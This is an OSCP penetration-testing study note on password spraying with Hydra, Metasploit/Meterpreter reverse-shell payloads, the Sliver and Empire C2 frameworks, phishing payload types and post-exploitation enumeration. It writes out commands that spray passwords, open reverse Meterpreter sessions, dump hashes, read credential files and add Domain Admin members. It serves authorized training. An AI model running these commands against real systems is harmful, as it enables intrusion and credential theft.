---
title: Initial access, payloads, and situational awareness
description: gaining access, C2, payloads, and post-exploitation awareness
tags:
  - oscp
  - initial-access
  - c2
  - post-exploitation
---

# Initial access, payloads, and situational awareness

[[OSCP/03-Initial-Access/README|Phase guide]] · [[OSCP/03-Initial-Access/README#Choose a supported path|Practical checklist]] · [[OSCP/03-Initial-Access/README#Session record|Session record]]

Use these notes within the authorized scope and rules of engagement. Keep access supplied by the lab separate from access demonstrated during testing.

## Topics

1. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#1. Gaining access — the big picture|Gaining access — the big picture]]
2. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#2. Password guessing & spraying|Password guessing & spraying (Hydra)]]
3. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#3. Exploitation concepts|Exploitation concepts]]
4. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#4. Exploit categories|Exploit categories (service-side, client-side, local privesc)]]
5. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#5. Metasploit & Meterpreter|Metasploit & Meterpreter]]
6. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#6. Assumed Breach model|Assumed Breach model]]
7. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#7. Command & Control (C2) concepts|Command & Control (C2) concepts]]
8. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#8. Sliver (Go C2)|Sliver (Go C2)]]
9. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#9. Empire|Empire]]
10. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#10. Payloads (delivery types)|Payloads (delivery types)]]
11. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#11. Post-exploitation & situational awareness|Post-exploitation & situational awareness]]
12. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#12. Linux situational awareness|Linux situational awareness]]
13. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#13. Windows situational awareness|Windows situational awareness]]
14. [[OSCP/03-Initial-Access/Initial-Access-Payloads-Situational-Awareness#14. Seatbelt|Seatbelt]]

---

## How this maps to the vault

- Password spraying / guessing → [[OSCP/03-Initial-Access/Credential-Attacks|Credential attacks]], [[OSCP/Reference/Credentials|credentials reference]]
- Exploitation of services → [[OSCP/03-Initial-Access/Service-Exploitation|Service and version exploitation]]
- Metasploit / Meterpreter → [[OSCP/Reference/Metasploit|Metasploit reference]], [[OSCP/Reference/Shells|shells reference]]
- Sliver / C2 → [[OSCP/Reference/Sliver|Sliver reference]]
- Pivoting (routes, port forwards) → [[OSCP/07-Pivoting/README|Pivoting and lateral movement]]
- Situational awareness / post-ex → [[OSCP/02-Enumeration/README|enumeration]], [[OSCP/04-Linux-Escalation/04-Linux-Privilege-Escalation|Linux privesc]], [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation|Windows privesc]]

---

## 1. Gaining access — the big picture

Exploits are *not* the whole game. After popping one box, attackers usually pivot via **password attacks** (reuse, spraying) — the two feed each other. Three broad access paths:
- Exploitation of **public-facing services** ("real" exploitation)
- **Social engineering / phishing** with payloads
- **Password attacks** against exposed auth

You must identify targets before any of this.

---

## 2. Password guessing & spraying

**Why it works:** users reuse passwords across internal + third-party sites, and rotation policies push predictable patterns.

**Password spraying** describes attempts using the same password across multiple accounts. Affected accounts can still lock out. Record any account disruption separately from successful authentication.
- Seasonal/date patterns: `<Season><Year>` (e.g. `Winter2024`), `Fall2024!`, `<Month><Year>`.
- Build username lists from recon (format like `jdoe` / `johndoe@target.com`) + region-common names (US Census surname data → "statistically likely usernames").

### Account lockout awareness (do this first)

- Know the **lockout threshold** and the **observation window** before spraying — too many guesses inside the window locks accounts.
- Check domain policy from any domain account:

  ```cmd
  net accounts
  ```

  (and PowerShell / `GetFGPP` for **Fine-Grained Password Policies** — note you can't always read FGPP details without rights).
- Space guesses out past the observation window so the bad-count resets.

### THC-Hydra — network login guesser

CLI tool (GUI = xHydra). Targets many protocols (SSH, SMB, RDP, HTTP, etc.).

```bash
hydra -l root -P passwords.txt ssh://1.2.3.4:2222
```

**Core flags:**

| Flag               | Meaning                                       |
|--------------------|-----------------------------------------------|
| `-l user`          | single **l**ogin name                         |
| `-L users.txt`     | **L**ist of usernames                         |
| `-p pass`          | single **p**assword                           |
| `-P passwords.txt` | **P**assword list                             |
| `-C creds.txt`     | combined `user:password` file (one pair/line) |
| `-M targets.txt`   | **M**ultiple targets from a file              |
| `-t N`             | parallel tasks (lower = gentler, e.g. `-t 1`) |
| `-u`               | loop users per password first (spray-style)   |
| `-m opts`          | module-specific options                       |
| `-U module`        | show a module's options                       |

**Examples:**

```bash
hydra -L users.txt -p password1 -t 1 smb://1.2.3.4        # spray one password, slow
hydra -u -L users.txt -P passwords.txt 10.130.10.5 smb2   # loop users per password
hydra -C creds.txt -M windows-hosts.txt smb2              # reuse known creds across hosts
hydra -l jsouik -p 'P@ssw0rd!' -M windows-hosts.txt smb2
# SMB with a domain: pass workgroup/domain via -m
hydra -C creds.txt dc01.example.com smb2 -m workgroup:{EXAMPLE}
```

- Proxy support via env var: `export HYDRA_PROXY=socks5://user:pass@127.0.0.1:9150`
- **`pw-inspector`** (ships with Hydra) trims wordlists to a policy: `-i infile -o outfile`, plus length/charset filters so you don't waste guesses on non-compliant passwords.
- Alt tool: **Patator** (more granular). (Hydra = simpler, Patator = finer control.)

---

## 3. Exploitation concepts

- **Exploit** = code/technique that abuses a vulnerability to cause unintended behavior → run commands.
- Outcome ranges from **limited** (low-priv user) to **superuser** (UID 0 / Administrator / SYSTEM). Limited access → escalate later.
- Not every engagement includes exploitation — some clients want only vuln/port lists. Exploitation **confirms** real risk (removes false positives) and enables pivoting.

---

## 4. Exploit categories

1. **Service-side** — attack a listening network service directly.
2. **Client-side** — target the user's apps (browsers, Office, Adobe Reader, Java runtimes). Needs the victim to open/click something.
3. **Local privilege escalation** — you already have limited code execution; abuse a flawed high-priv program/service (e.g., SUID-root on Linux, high-priv Windows services) to get root/SYSTEM.

**Client-side campaign safety (staying in scope):**
- Dangerous pattern: email in-scope addresses and exploit anyone who clicks — emails get **forwarded** out of scope, NAT hides real IPs.
- Safer **two-phase** approach: Phase 1 = a benign link that just **counts clicks** (no exploit); Phase 2 = coordinate with willing, in-scope users who knowingly browse to your exploit URL.
- **Guardrails** = conditions baked into a payload so it only fully runs under criteria (e.g., refuse to execute in a VM / outside target) — reduces out-of-scope blast radius.

**Local privesc helpers:**
- Linux: **Linux Exploit Suggester** (`github.com/mzet-/linux-exploit-suggester`); historic "Enlightenment" pack (~dozen UID-0 exploits).
- Windows: Metasploit **post** modules + Meterpreter `getsystem`.

---

## 5. Metasploit & Meterpreter

**Framework model:** separate **exploits** from **payloads** so you mix-and-match. For one exploit you often have a dozen compatible payloads.

**Key programs:**

| Program      | Use                                                                   |
|--------------|-----------------------------------------------------------------------|
| `msfconsole` | the main console (TAB-complete, all commands) — **use this**          |
| `msfvenom`   | turn a payload into a standalone file (exe/elf/raw/etc.) or shellcode |
| `msfrpcd`    | RPC daemon (TCP 55553) — not for pentests generally                   |
| `msfd`       | network-listener daemon (localhost by default) — avoid for pentests   |

**Module dirs:** `exploits/`, `payloads/`, `post/` (post-exploitation plundering).

### Core msfconsole workflow

```text
msf6 > search <term>                 # find a module
msf6 > use exploit/<path>            # select an exploit
msf6 > show options                  # see required settings
msf6 > set RHOSTS 10.130.10.10       # target host(s)
msf6 > set RPORT 445                 # target port (if needed)
msf6 > set PAYLOAD windows/meterpreter/reverse_tcp
msf6 > set LHOST 10.130.10.5         # YOUR listener IP
msf6 > set LPORT 4444               # YOUR listener port
msf6 > exploit                       # (alias: run) launch
meterpreter >                        # session opens
```

**Setting glossary:**
- `RHOSTS/RHOST` = remote target(s); `RPORT` = target port.
- `LHOST/LPORT` = **your** attacker IP/port the payload calls back to.
- `PAYLOAD` = what runs on success (shell vs. Meterpreter).
- `set` = this module only; `setg` = global across modules.

### Payload/stager families

- `shell_reverse_tcp` — plain reverse shell back to you (self-contained).
- **Staged** `reverse_tcp` — small **stager** makes the outbound TCP connection, then pulls the larger stage (e.g., Meterpreter). Two-step: stager connects → Meterpreter stage loads.
- `reverse_ipv6_tcp` — same over IPv6.
- `reverse_tcp_allports` — cycles outbound ports 1–65535 to find one the firewall allows.
- **Reverse** (target → you) beats **bind** (you → target) through NAT/firewalls.

### Meterpreter commands (in-session)

| Command                      | Does                                                      |
|------------------------------|-----------------------------------------------------------|
| `sysinfo`                    | hostname + OS type                                        |
| `getuid`                     | which user Meterpreter runs as (e.g., SYSTEM)             |
| `getsystem`                  | attempt local privesc to SYSTEM                           |
| `hashdump`                   | dump local password hashes                                |
| `ipconfig`                   | interfaces: name, MAC, IP, netmask                        |
| `migrate <pid>`              | move Meterpreter into another process (stealth/stability) |
| `screenshot -p my.jpg`       | grab the desktop                                          |
| `background` (CTRL-Z)        | drop session to background, back to `msf6 >`              |
| `sessions` / `sessions -i N` | list / interact with sessions                             |
| `use priv` / `use <module>`  | load an extension                                         |

### Pivoting through a session (route)

```text
meterpreter > (CTRL-Z)             # background session to Victim1
msf6 > route add <subnet> <mask> <session_id>   # send traffic via Victim1
meterpreter > portfwd add -l 9999 -p 22 -r Target2   # local 9999 → Target2:22
```

- `route` tells MSF to send module traffic through a compromised host.
- `portfwd add -l <localport> -p <remoteport> -r <remotehost>` = tunnel a port through the session.

### Multi-target flow (reuse console)

```text
msf6 > use exploit1
msf6 > set RHOSTS victim1
msf6 > set PAYLOAD windows/meterpreter/reverse_tcp
msf6 > exploit        # → background with CTRL-Z
msf6 > use exploit2
msf6 > set RHOSTS victim2
msf6 > exploit
```

---

## 6. Assumed breach model

Instead of burning days getting the first foothold, the client **grants** you an initial foothold (a workstation/creds) and the test focuses on what an attacker does **after** breach — privesc, lateral movement, domain compromise. More realistic coverage of internal risk per dollar/hour.

---

## 7. Command & control (C2) concepts

C2 lets you manage many compromised hosts efficiently. Vocabulary:
- The agent on the target is the **implant** / **beacon** (Cobalt Strike = *Beacon*, Sliver = *Implant*, Covenant = *Grunt*).
- **Persistence** is a separate capability. A live C2 session alone does not show that access will survive a restart.
- Design concerns: egress protocol choice, encryption, obfuscation to evade AV/EDR.

---

## 8. Sliver (Go C2)

BishopFox **Sliver** — cross-platform (Windows/Linux/macOS) C2 in Golang, with per-binary obfuscation. Three parts: **C2 server**, **operator clients**, **implants**.

**Opsec/features:**
- Per-payload + per-operator **RSA keypairs** (one reversed implant doesn't expose everyone).
- **Multiple egress protocols** per implant: TCP, mTLS, HTTP/S, DNS — fails over if one is blocked; proxy-aware for HTTP/S.
- **Dynamic per-binary code gen + obfuscation** to dodge signatures.
- Run/embed **.NET assemblies in memory**; **DNS canaries** (alert if a blue-teamer detonates the binary); logging per operator (collaborative).
- Payload formats: Windows shellcode/exe, Linux **ELF** + shared libs, macOS **Mach-O**.
- Evasions: parent-process spoofing, stock-DLL reload, execution **guardrails**, SMB **daisy-chain** pivoting through an existing implant.

**Server/operator setup (Slingshot path `/opt/sliver`, installer default `/root`):**

```bash
cd /opt/sliver
# create an operator profile + config to hand out
./sliver-server operator --name name --lhost 1.2.3.4 --save name.cfg
# operator imports the config, then connects
./sliver-client import name_1.2.3.4.cfg
./sliver-client            # connect and select the team server
```

- `operator --name --lhost --save` generates a `.cfg` you share with a teammate; `import` loads it. Multiple operators can drive the same implants.

**Useful implant commands:**
- `getsystem` — escalate high-integrity → SYSTEM (less-signatured than Meterpreter's).
- `backdoor` — inject shellcode into an on-disk exe so it runs each launch.
- `psexec` — built-in lateral movement module.
- `msf` / `msf-inject` — run Metasploit payloads in/through a process.
- Token theft / create logon sessions with supplied creds.

---

## 9. Empire

PowerShell/Python post-exploitation C2 (agents, modules, listeners). Lab covers useful features including **local privilege escalation** modules.

---

## 10. Payloads (delivery types)

Many payloads aren't exploits at all — they abuse **built-in functionality** + social engineering for initial access (phishing).

| Type                | Notes                                                                                                                             | Defense angle                                                   |
|---------------------|-----------------------------------------------------------------------------------------------------------------------------------|-----------------------------------------------------------------|
| **Office Macros**   | VBA; macro-enabled formats end in **m** (`.docm` vs `.docx`); old `.doc`/`.xls` also carry macros. Commonly load + run shellcode. | Block macros via **GPO/ADMX**; Mark-of-the-Web / Protected View |
| **Office DDE**      | Dynamic Data Exchange can run commands; Excel & Outlook still support it by default                                               | Disable DDE auto-update                                         |
| **ISO**             | Archive of an optical disc; double-click mounts it → **bypasses MOTW** on contents                                                | Block ISO at mail gateway                                       |
| **Zip (encrypted)** | Hides contents from mail filters; user must extract (extra step)                                                                  | Inspect/limit encrypted archives                                |
| **LNK**             | Shortcut pointing at `cmd.exe`/`wmic.exe` (`/format:URL` to pull JScript/VBScript) → runs next stage                              | Alert on LNK→script-host spawns                                 |

- `msfvenom` converts an MSF payload into these standalone artifacts/shellcode; C2 frameworks can export VBA/shellcode for the chosen delivery type.

---

## 11. Post-exploitation & situational awareness

Once you have a shell, **re-orient** on every new host: who am I, what can I reach, what's worth taking. Network state is a cheap target inventory:

```bash
# Linux
netstat -natu            # all TCP+UDP usage (listening + connected)
ss -t state established   # established TCP (modern replacement)
arp -a                    # ARP cache = hosts recently talked to
```

```cmd
:: Windows
netstat -na
arp -a
ipconfig /displaydns     :: cached DNS names recently resolved
```

---

## 12. Linux situational awareness

```bash
cat /etc/passwd                              # all accounts
cat /etc/passwd | cut -d: -f1 > users.txt    # just usernames
cat /etc/group                               # group membership
# readable bash history across users (-perm -4 = world-readable bit)
find /home -name .bash_history -perm -4 2>/dev/null
```

Credential targets: `/etc/passwd` + `/etc/shadow` (hashes). Also check history files, SSH keys, config files for creds. `2>/dev/null` hides permission-denied noise.

---

## 13. Windows situational awareness

```cmd
whoami                                   :: current logon name
net user                                 :: local users
net localgroup                           :: local groups
net localgroup administrators            :: members of local Administrators
net user logon_name password /add        :: add a local user  (cleanup after!)
net localgroup administrators logon_name /add   :: add to local admins
net user logon_name /del                 :: delete the user (cleanup)
net localgroup group logon_name /del     :: remove from group (cleanup)
```

**Domain recon with `net`:**

```cmd
net user USERNAME /domain                 :: domain account detail (groups, backup paths)
net user /domain                          :: all domain users
net group /domain                         :: domain groups
net group "Domain Admins" /domain         :: DA members
net group "Domain Admins" username /domain /add   :: (if you have rights) add to DA
reg query KeyName                         :: read registry (configs, creds, autoruns)
```

- `net user … /domain` queries a DC, not the local SAM. `net1.exe` exists as a fallback for older `net user /times` bugs.
- **Always clean up** any accounts/group changes and record them for the report.

---

## 14. Seatbelt

C# host-enumeration tool — runs dozens of "safety check" queries (creds, tokens, logons, patches, interesting files) on Windows. Part of the **GhostPack** family alongside **SharpUp** (PowerUp in C#), **SharpDump** (minidump/LSASS), **SharpWMI**.

```cmd
Seatbelt.exe <Command> [Command2 …]        :: run one or more checks
Seatbelt.exe "Command argument"            :: quote to pass an argument
Seatbelt.exe -group=groupname              :: run a group (e.g. -group=all, -group=user, -group=system)
```

---

## Quick command cheat-sheet

```bash
# Password spraying
net accounts                                  # lockout policy (Windows)
hydra -L users.txt -p 'Winter2024!' -t 1 -u smb://dc01     # spray one pw, slow
hydra -C creds.txt -M hosts.txt smb2                        # reuse creds

# Metasploit
msfconsole
  search <cve/term>; use exploit/<path>; show options
  set RHOSTS <ip>; set LHOST <you>; set LPORT 4444
  set PAYLOAD windows/meterpreter/reverse_tcp; exploit
# Meterpreter
  sysinfo; getuid; getsystem; hashdump; ipconfig; migrate <pid>; screenshot -p x.jpg
  background; sessions -i <n>
  route add <net> <mask> <sid>; portfwd add -l 9999 -p 22 -r <host>

# Sliver
cd /opt/sliver
./sliver-server operator --name op --lhost <ip> --save op.cfg
./sliver-client import op_<ip>.cfg

# Post-ex situational awareness
# Linux:  netstat -natu ; ss -t state established ; arp -a ; cat /etc/passwd
# Windows: whoami ; net user ; net localgroup administrators ; net group "Domain Admins" /domain
Seatbelt.exe -group=all
```

**Quick reference:** Hydra `-l/-L/-p/-P/-C/-M/-t/-u`; MSF `RHOSTS/LHOST/LPORT/PAYLOAD/set vs setg`; Meterpreter `getuid/getsystem/hashdump/migrate/background`; staged vs. non-staged payloads (`reverse_tcp` vs `shell_reverse_tcp`).
